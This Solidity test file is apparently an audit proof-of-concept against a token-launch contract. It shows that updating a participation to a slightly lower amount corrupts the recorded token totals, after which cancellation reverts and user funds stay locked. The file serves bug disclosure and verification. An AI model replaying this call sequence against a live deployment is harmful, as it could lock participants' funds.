// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";
import "../../src/Launch.sol";

contract Exploit_175_L05_r2 is ExhibitHarness {
    bytes32 constant PART_USER2 = "user2part";
    bytes32 constant PART_USER1 = "user1part";
    bytes32 constant PART_USER1_NEW = "user1partnew";
    bytes32 constant USER2_ID = "user2id";
    bytes32 constant USER1_ID = "user1id";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _setPrice(2e18);

        _beforeProbe();

        _attack();

        _afterProbe();
    }

    function _setPrice(uint256 price) private {
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: price, isEnabled: true})
        );
    }

    function _beforeProbe() private {
        ParticipationRequest memory req = _makeParticipateRequest(PART_USER2, USER2_ID, user2, 500e18);
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user2);
        currency.approve(address(launch), 1000e18);
        launch.participate(req, sig);
        vm.stopPrank();

        CancelParticipationRequest memory cancelReq = _makeCancelRequest(PART_USER2, USER2_ID, user2);
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));
        vm.prank(user2);
        bool okBefore = _probe(
            "cancel",
            address(launch),
            abi.encodeCall(Launch.cancelParticipation, (cancelReq, cancelSig))
        );
        assertTrue(okBefore, "before probe failed");
    }

    function _attack() private {
        ParticipationRequest memory req = _makeParticipateRequest(PART_USER1, USER1_ID, user1, 1000e18);
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 2000e18);
        launch.participate(req, sig);
        vm.stopPrank();

        UpdateParticipationRequest memory upd =
            _makeUpdateRequest(PART_USER1, PART_USER1_NEW, USER1_ID, user1, 1000e18 - 1);
        bytes memory updSig = _signRequest(abi.encode(upd));
        vm.prank(user1);
        launch.updateParticipation(upd, updSig);

        uint256 recorded = launch.getUserTokensByLaunchGroup(testLaunchGroupId, USER1_ID);
        assertTrue(recorded != 1000e18 - 1, "accounting not corrupted");
    }

    function _afterProbe() private {
        CancelParticipationRequest memory cancelReq = _makeCancelRequest(PART_USER1_NEW, USER1_ID, user1);
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));
        vm.prank(user1);
        bool okAfter = _probe(
            "cancel",
            address(launch),
            abi.encodeCall(Launch.cancelParticipation, (cancelReq, cancelSig))
        );
        assertFalse(okAfter, "cancel should revert after corruption");
    }

    function _makeParticipateRequest(bytes32 partId, bytes32 userId, address user, uint256 tokenAmount)
        private
        view
        returns (ParticipationRequest memory)
    {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _makeUpdateRequest(
        bytes32 prevId,
        bytes32 newId,
        bytes32 userId,
        address user,
        uint256 tokenAmount
    ) private view returns (UpdateParticipationRequest memory) {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _makeCancelRequest(bytes32 partId, bytes32 userId, address user)
        private
        view
        returns (CancelParticipationRequest memory)
    {
        return CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
